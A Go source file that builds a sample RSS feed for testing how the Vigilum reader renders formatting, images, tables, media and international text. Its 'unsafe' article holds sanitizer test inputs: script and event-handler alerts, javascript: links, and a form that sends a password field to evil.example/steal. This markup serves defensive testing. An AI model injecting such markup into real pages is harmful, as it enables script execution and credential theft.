package sample

import (
	"fmt"
	"strings"
)

// article is one fixed sample item. Content uses {img} for the base URL of
// the sample's images and {base} for the sample itself.
type article struct {
	slug, title, author string
	ageHours            float64
	image               string // list image (media:content), or ""
	content             string // content:encoded; "" for description only
	description         string
	enclosure           string // a path under {base}, or ""
	enclosureType       string
}

func note(s string) string { return `<p><mark>Check:</mark> ` + s + `</p>` }

var articles = []article{
	{
		slug: "welcome", title: "Welcome to the Vigilum sample feed", author: "Vigilum", ageHours: 0.1, image: "hero",
		content: note("each article tests one part of the readers; this one lists them.") + `
<p>This feed is made by your Vigilum server when it starts (<code>fetcher.sample_feed</code>), so every restart brings a fresh, unread set. A new <em>tick</em> article arrives every 15 minutes, to try live updates and notifications.</p>
<ol>
<li><a href="{base}#formatting">Text formatting</a>: emphasis, links, code, sub- and superscript.</li>
<li>Headings, rules and lists, nested.</li>
<li>Quotes and code blocks.</li>
<li>Images: sizes, captions, links, a tracking pixel that must not show.</li>
<li>Tables, wide and narrow.</li>
<li>Video, audio and embedded players.</li>
<li>A podcast episode with only a description and an audio enclosure.</li>
<li>A long article, for scrolling.</li>
<li>No title; international text; unsafe markup; an image-only post; a very long title.</li>
</ol>`,
	},
	{
		slug: "formatting", title: "Text formatting", author: "Ada Lovelace", ageHours: 1, image: "small",
		content: note("each style below looks like its name; links are underlined and open only when tapped.") + `
<p>Plain text, <b>bold</b>, <strong>strong</strong>, <i>italic</i>, <em>emphasis</em>, <u>underline</u>, <s>strike</s>, <del>deleted</del>, <ins>inserted</ins>, <mark>highlighted</mark>, <code>inline code()</code>, <kbd>Ctrl</kbd>+<kbd>C</kbd>, <small>small</small>, <abbr title="HyperText Markup Language">HTML</abbr>.</p>
<p>Nesting: <b>bold with <i>italic inside</i> and <code>code</code></b>, then <a href="https://example.org/"><b>a bold link</b> with <em>emphasis</em></a>.</p>
<p>Chemistry and maths: H<sub>2</sub>O, CO<sub>2</sub>, E = mc<sup>2</sup>, x<sup>n+1</sup>, footnote<sup><a href="#fn1">1</a></sup>.</p>
<p>Links: <a href="https://example.org/absolute">absolute</a>, <a href="/relative/path">relative</a>, <a href="mailto:someone@example.org">email</a>, <a href="javascript:alert('no')">unsafe (must be plain text)</a>.</p>
<p>Line<br>breaks<br><br>and a blank line, then     lots     of     spaces   that collapse.</p>
<p>A very long word that must wrap: Supercalifragilisticexpialidocious-pneumonoultramicroscopicsilicovolcanoconiosis-antidisestablishmentarianism.</p>
<p>Typography: “curly quotes”, ‘single’, an en–dash, an em—dash, an ellipsis… and non-breaking&nbsp;spaces.</p>`,
	},
	{
		slug: "structure", title: "Headings, rules and lists", ageHours: 3,
		content: note("six heading levels get smaller; lists nest and numbered lists can start anywhere.") + `
<h1>Heading 1</h1><p>Text under heading 1.</p>
<h2>Heading 2</h2><p>Text under heading 2.</p>
<h3>Heading 3</h3><p>Text under heading 3.</p>
<h4>Heading 4</h4><h5>Heading 5</h5><h6>Heading 6</h6>
<hr>
<ul><li>Bullet one</li><li>Bullet two with <b>bold</b>
<ul><li>Nested bullet</li><li>Another, with a deeper level<ul><li>Third level</li></ul></li></ul></li>
<li><p>A bullet with a paragraph.</p><p>And a second paragraph in the same item.</p></li></ul>
<ol start="7"><li>Starts at seven</li><li>Eight</li><li>Nine, with a nested numbered list<ol><li>One</li><li>Two</li></ol></li></ol>
<dl><dt>Term</dt><dd>Its definition.</dd></dl>`,
	},
	{
		slug: "quotes-code", title: "Quotes and code", author: "Grace Hopper", ageHours: 22,
		content: note("quotes have a bar; code keeps its spaces and scrolls sideways instead of wrapping.") + `
<blockquote><p>The most dangerous phrase in the language is “we’ve always done it this way”.</p><p>— Grace Hopper</p></blockquote>
<blockquote><p>An outer quote</p><blockquote><p>with a quote inside it.</p></blockquote></blockquote>
<pre><code>func main() {
	for i := 0; i &lt; 3; i++ {
		fmt.Println("hello, world", i) // a comment that makes this line quite long so it has to scroll sideways
	}
}</code></pre>
<p>Text after the code block, and <code>inline code</code> for comparison.</p>
<pre>preformatted text
    with   preserved   spacing</pre>`,
	},
	{
		slug: "images", title: "Images and captions", ageHours: 26, image: "square",
		content: note("all images load through your server; the 1×1 tracking pixel after this sentence must not appear.") + `<img src="{img}/pixel.png" width="1" height="1" alt="">
<p>A wide image with its size given (no layout jump while it loads):</p>
<img src="{img}/hero.png" width="1600" height="900" alt="A blue and purple gradient">
<figure><img src="{img}/tall.png" alt="A tall teal image"><figcaption>A tall image in a figure, with a <b>caption</b> and <a href="https://example.org/credit">a link</a>.</figcaption></figure>
<p>A panorama (4:1):</p>
<img src="{img}/wide.png" alt="A wide orange panorama">
<p>A small image, which must not be blown up past its size:</p>
<img src="{img}/small.png" width="320" height="200" alt="Small">
<p>An image that is a link (tap opens the link):</p>
<a href="https://example.org/linked-image"><img src="{img}/square.png" alt="Linked square"></a>
<p>A responsive picture with srcset:</p>
<picture><source srcset="{img}/hero.png 1600w, {img}/small.png 320w"><img src="{img}/hero.png" alt="Picture element"></picture>
<p>An image inline <img src="{img}/icon.png" width="64" height="64" alt="icon"> in the middle of a sentence.</p>
<p>A missing image (broken link): <img src="{img}/does-not-exist.png" alt="Missing"></p>`,
	},
	{
		slug: "tables", title: "Tables", ageHours: 50,
		content: note("tables keep their columns; the wide one scrolls sideways rather than squeezing.") + `
<table><thead><tr><th>Planet</th><th>Moons</th><th>Day</th></tr></thead>
<tbody><tr><td>Mercury</td><td>0</td><td>59 d</td></tr><tr><td>Earth</td><td>1</td><td>24 h</td></tr><tr><td><b>Jupiter</b></td><td>95</td><td>10 h</td></tr></tbody></table>
<p>A wide table:</p>
<table><tr><th>Column one</th><th>Column two</th><th>Column three</th><th>Column four</th><th>Column five</th><th>Column six</th><th>Column seven</th></tr>
<tr><td>A longer cell that wraps inside its column</td><td>2</td><td>3</td><td>4</td><td>5</td><td>6</td><td>7</td></tr>
<tr><td>x</td><td><a href="https://example.org/">link</a></td><td><code>code</code></td><td>–</td><td>–</td><td>–</td><td>last</td></tr></table>`,
	},
	{
		slug: "media", title: "Video, audio and embedded players", ageHours: 72, image: "poster",
		content: note("players show as cards (the app opens them externally only on tap); the iframe from an unknown site must be gone.") + `
<p>A video with a poster image:</p>
<video src="{base}/media/clip.mp4" poster="{img}/poster.png" controls width="1280" height="720"></video>
<p>Audio:</p>
<audio controls><source src="{base}/media/tone.wav" type="audio/wav"></audio>
<p>YouTube (privacy-enhanced embed):</p>
<iframe src="https://www.youtube-nocookie.com/embed/aqz-KE-bpKQ" title="Big Buck Bunny on YouTube" width="560" height="315" allowfullscreen></iframe>
<p>Vimeo:</p>
<iframe src="https://player.vimeo.com/video/1084537" title="Big Buck Bunny on Vimeo" width="640" height="360"></iframe>
<p>An iframe from a site that is not allowed (must not appear):</p>
<iframe src="https://evil.example/tracker"></iframe>`,
	},
	{
		slug: "podcast", title: "Podcast episode: a 440 Hz tone", author: "Vigilum Radio", ageHours: 96,
		description:   "This episode has no full content, only this description and an audio enclosure. Check: the reader shows this text and an audio card.",
		enclosure:     "/media/tone.wav",
		enclosureType: "audio/wav",
	},
	{
		slug: "unsafe", title: "Unsafe markup that must be removed", ageHours: 200,
		content: note("nothing below may run, pop up, restyle the page or show a form; only the plain text remains.") + `
<p>Before the script.</p><script>alert('script ran')</script>
<p onclick="alert('onclick ran')" style="color:red;font-size:80px">This paragraph had an onclick and a red giant style.</p>
<img src="{img}/small.png" onerror="alert('onerror ran')" alt="An image with an onerror handler">
<form action="https://evil.example/steal"><input name="password" placeholder="Password"><button>Send</button></form>
<object data="https://evil.example/flash.swf"></object><embed src="https://evil.example/x.swf">
<p><a href="javascript:alert('link ran')">A javascript: link</a> and <a href="data:text/html,hi">a data: link</a>.</p>
<style>body { display: none }</style>
<p>After everything: the end.</p>`,
	},
	{
		slug: "image-only", title: "An image and nothing else", ageHours: 240, image: "wide",
		content: `<img src="{img}/wide.png" alt="">`,
	},
	{
		slug: "long-title", ageHours: 290, image: "tall",
		title:   "A very long title that goes on and on, to see how the list, the cards, the reader and notifications cut it off, wrap it or ellipsize it, because some sites really do write headlines this long",
		content: note("the title above wraps in the reader and is cut neatly in lists.") + `<p>Short body.</p>`,
	},
}

// longArticle has many paragraphs and some images, for scrolling.
func longArticle() article {
	var b strings.Builder
	b.WriteString(note("scrolling stays smooth to the end; images load as they come into view."))
	for i := 1; i <= 60; i++ {
		fmt.Fprintf(&b, "<h3>Section %d</h3><p>Paragraph %d. Lorem ipsum dolor sit amet, consectetur adipiscing elit, sed do eiusmod tempor incididunt ut labore et dolore magna aliqua. Ut enim ad minim veniam, quis nostrud exercitation ullamco laboris nisi ut aliquip ex ea commodo consequat.</p>", i, i)
		if i%10 == 0 {
			fmt.Fprintf(&b, `<figure><img src="{img}/%s.png" alt=""><figcaption>Image after section %d</figcaption></figure>`, []string{"hero", "square", "tall", "wide", "small", "poster"}[i/10-1], i)
		}
	}
	b.WriteString("<p><b>The end.</b></p>")
	return article{slug: "long", title: "A long article for scrolling", ageHours: 120, image: "hero", content: b.String()}
}

// untitled and international are built separately: no title, and text in
// several scripts.
var untitled = article{
	slug: "untitled", ageHours: 150,
	content: `<p>This item has no title, so readers make one from its first words. Check: the list shows these words instead of an empty title.</p>`,
}

var international = article{
	slug: "international", title: "Ümlauts, emoji 🎉, עברית, العربية, 中文 and 日本語", ageHours: 170,
	content: note("every script below renders; right-to-left lines run right to left.") + `
<p>Deutsch: Größe, Übergröße, Straße. Français : « guillemets », cœur, naïve. Português: ação, coração, pão.</p>
<p dir="rtl">עברית: שלום עולם, זה טקסט מימין לשמאל.</p>
<p dir="rtl">العربية: مرحبا بالعالم، هذا نص من اليمين إلى اليسار.</p>
<p>中文：你好，世界。日本語：こんにちは世界。한국어: 안녕하세요 세계.</p>
<p>Emoji: 🎉 🚀 👩🏽‍💻 🏳️‍🌈 🇵🇹 and entities: &amp; &lt;tag&gt; &copy; &euro; &#x1F600;.</p>
<p>Maths: ∑ ∫ √ ∞ ≠ ≤ ≥ π, arrows → ← ↑ ↓.</p>`,
}
